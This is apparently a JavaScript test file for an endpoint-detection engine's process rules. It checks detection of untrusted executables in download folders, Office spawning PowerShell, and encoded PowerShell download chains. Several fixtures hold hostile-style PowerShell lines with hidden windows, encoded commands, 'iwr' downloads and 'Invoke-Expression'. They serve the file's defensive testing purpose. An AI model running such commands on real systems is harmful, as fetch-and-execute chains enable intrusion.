const { strict: assert } = require('assert')
const { rmSync } = require('fs')
const { join, resolve } = require('path')
const { spawnSync } = require('child_process')
const { createCompiledModuleResolver } = require('./lib/compiled-module-path')

const root = resolve(__dirname, '..')
const electronRoot = join(root, 'src', 'electron')
const outputRoot = join(electronRoot, '.edr-p0-process-rules-test-build')
const compiler = join(electronRoot, 'node_modules', 'typescript', 'bin', 'tsc')
const sources = ['edr_types.ts', 'edr_rule_catalog.ts', 'edr_rule_health.ts', 'edr_command_line.ts', 'edr_rules/process_rules.ts', 'edr_engine.ts']
  .map((name) => join(electronRoot, 'main', 'modules', name))
const compiledModule = createCompiledModuleResolver(outputRoot, electronRoot)

function compile() {
  rmSync(outputRoot, { recursive: true, force: true })
  const result = spawnSync(process.execPath, [compiler, '--target', 'ES2022', '--module', 'commonjs', '--moduleResolution', 'node',
    '--strict', '--skipLibCheck', '--rootDir', electronRoot, '--outDir', outputRoot, ...sources], { cwd: electronRoot, encoding: 'utf8' })
  if (result.status !== 0) throw new Error(`EDR P0 process rule compilation failed:\n${result.stdout}${result.stderr}`)
}

function start(engine, processKey, pid, timestampMs, commandLine = '') {
  return engine.ingest({ schemaVersion: 1, type: 'process_start', processKey, pid, timestampMs,
    processName: engine.getProcess(processKey)?.processName, details: { commandLine } })
}

function main() {
  try {
    compile()
    const { tokenizeWindowsCommandLine, inspectScriptCommandLine } = require(compiledModule('main/modules/edr_command_line.ts'))
    const { EdrEngine, createDefaultEdrPolicy } = require(compiledModule('main/modules/edr_engine.ts'))

    assert.deepEqual(tokenizeWindowsCommandLine('powershell.exe -NoP -EncodedCommand "SQBFAFgA"'),
      ['powershell.exe', '-NoP', '-EncodedCommand', 'SQBFAFgA'])
    const command = inspectScriptCommandLine('powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA; iwr https://example.test/a')
    assert(command.suspicious && command.executionSignals.includes('encoded') && command.effectSignals.includes('download'))
    assert.equal(inspectScriptCommandLine('powershell.exe -NoProfile -File C:\\Admin\\inventory.ps1').suspicious, false)

    const policy = createDefaultEdrPolicy()
    const engine = new EdrEngine({ policy })
    engine.observeProcessStart({ pid: 10, parentPid: 0, createTimeMs: 100, imagePath: 'C:\\Windows\\explorer.exe', processName: 'explorer.exe', available: true }, 100)
    engine.enrichProcess('10:100', { signatureTrusted: true, publisher: 'Microsoft Corporation' })
    engine.observeProcessStart({ pid: 11, parentPid: 10, createTimeMs: 200, imagePath: 'C:\\Users\\Alice\\Downloads\\drop.exe', processName: 'drop.exe', available: true }, 200)
    engine.enrichProcess('11:200', { signatureTrusted: false, sha256: 'a'.repeat(64) })
    let findings = start(engine, '11:200', 11, 201)
    assert(findings.some((item) => item.ruleId === 'EDR-PROC-001'), 'untrusted user-writable execution was not detected')

    engine.observeProcessStart({ pid: 12, parentPid: 10, createTimeMs: 300, imagePath: 'C:\\Users\\Alice\\Downloads\\signed.exe', processName: 'signed.exe', available: true }, 300)
    engine.enrichProcess('12:300', { signatureTrusted: true, publisher: 'Trusted Vendor' })
    findings = start(engine, '12:300', 12, 301)
    assert(!findings.some((item) => item.ruleId === 'EDR-PROC-001'), 'trusted signed executable produced a novelty finding')

    engine.observeProcessStart({ pid: 13, parentPid: 10, createTimeMs: 320, imagePath: 'C:\\Windows\\System32\\msiexec.exe', processName: 'msiexec.exe', available: true }, 320)
    engine.enrichProcess('13:320', { signatureTrusted: true, publisher: 'Microsoft Corporation' })
    engine.observeProcessStart({ pid: 14, parentPid: 13, createTimeMs: 330, imagePath: 'C:\\Users\\Alice\\AppData\\Local\\Programs\\Vendor\\app.exe', processName: 'app.exe', available: true }, 330)
    engine.enrichProcess('14:330', { signatureTrusted: false, sha256: 'b'.repeat(64) })
    findings = engine.ingest({ schemaVersion: 1, type: 'process_start', processKey: '14:330', pid: 14, timestampMs: 331,
      details: { installerTransaction: true, ownedInstallRoot: 'C:\\Users\\Alice\\AppData\\Local\\Programs\\Vendor', payloadSha256: 'b'.repeat(64) } })
    assert(!findings.some((item) => item.ruleId === 'EDR-PROC-001'), 'fully bound installer transaction was ignored')
    engine.observeProcessStart({ pid: 15, parentPid: 13, createTimeMs: 340, imagePath: 'C:\\Users\\Alice\\AppData\\Local\\Temp\\other.exe', processName: 'other.exe', available: true }, 340)
    engine.enrichProcess('15:340', { signatureTrusted: false, sha256: 'c'.repeat(64) })
    findings = engine.ingest({ schemaVersion: 1, type: 'process_start', processKey: '15:340', pid: 15, timestampMs: 341,
      details: { installerTransaction: true, ownedInstallRoot: 'C:\\Users\\Alice\\AppData\\Local\\Programs\\Vendor', payloadSha256: 'c'.repeat(64) } })
    assert(findings.some((item) => item.ruleId === 'EDR-PROC-001'), 'installer parent alone bypassed the owned-root constraint')

    engine.observeProcessStart({ pid: 20, parentPid: 10, createTimeMs: 400, imagePath: 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE', processName: 'WINWORD.EXE', available: true }, 400)
    engine.enrichProcess('20:400', { signatureTrusted: true, publisher: 'Microsoft Corporation' })
    engine.observeProcessStart({ pid: 21, parentPid: 20, createTimeMs: 500, imagePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', processName: 'powershell.exe', available: true }, 500)
    findings = start(engine, '21:500', 21, 501, 'powershell.exe -NoProfile -File C:\\Users\\Alice\\macro.ps1')
    assert(findings.some((item) => item.ruleId === 'EDR-PROC-002'), 'Office script-host child was not detected')

    engine.observeProcessStart({ pid: 30, parentPid: 10, createTimeMs: 600, imagePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', processName: 'powershell.exe', available: true }, 600)
    findings = start(engine, '30:600', 30, 601, 'powershell.exe -WindowStyle Hidden -EncodedCommand SQBFAFgA; iwr https://example.test/a')
    assert(!findings.some((item) => item.ruleId === 'EDR-PROC-003'), 'script candidate fired before a correlated effect')
    findings = engine.ingest({ schemaVersion: 1, type: 'network_connect', processKey: '30:600', pid: 30,
      timestampMs: 650, target: '203.0.113.20:443', details: { remoteAddress: '203.0.113.20' } })
    assert(findings.some((item) => item.ruleId === 'EDR-PROC-003'), 'encoded download chain was not correlated with its network effect')

    engine.observeProcessStart({ pid: 31, parentPid: 10, createTimeMs: 700, imagePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', processName: 'powershell.exe', available: true }, 700)
    start(engine, '31:700', 31, 701, 'powershell.exe -NoProfile -File C:\\Admin\\inventory.ps1')
    findings = engine.ingest({ schemaVersion: 1, type: 'network_connect', processKey: '31:700', pid: 31,
      timestampMs: 750, target: '203.0.113.21:443', details: { remoteAddress: '203.0.113.21' } })
    assert(!findings.some((item) => item.ruleId === 'EDR-PROC-003'), 'ordinary administration script produced an encoded-chain finding')

    engine.observeProcessStart({ pid: 32, parentPid: 10, createTimeMs: 800, imagePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', processName: 'powershell.exe', available: true }, 800)
    start(engine, '32:800', 32, 801, 'powershell.exe -EncodedCommand SQBFAFgA; Invoke-Expression $x')
    findings = engine.ingest({ schemaVersion: 1, type: 'file_write', processKey: '32:800', pid: 32,
      timestampMs: 801 + policy.scriptChainWindowMs + 1, path: 'C:\\Users\\Alice\\late.bin' })
    assert(!findings.some((item) => item.ruleId === 'EDR-PROC-003'), 'expired script candidate remained active')

    const status = engine.getStatus()
    assert.equal(status.ruleHealth.find((item) => item.ruleId === 'EDR-PROC-003').state, 'unsupported',
      'missing command-line sensor was not exposed')
    process.stdout.write('EDR P0 process rule tests passed.\n')
  } finally {
    rmSync(outputRoot, { recursive: true, force: true })
  }
}

main()
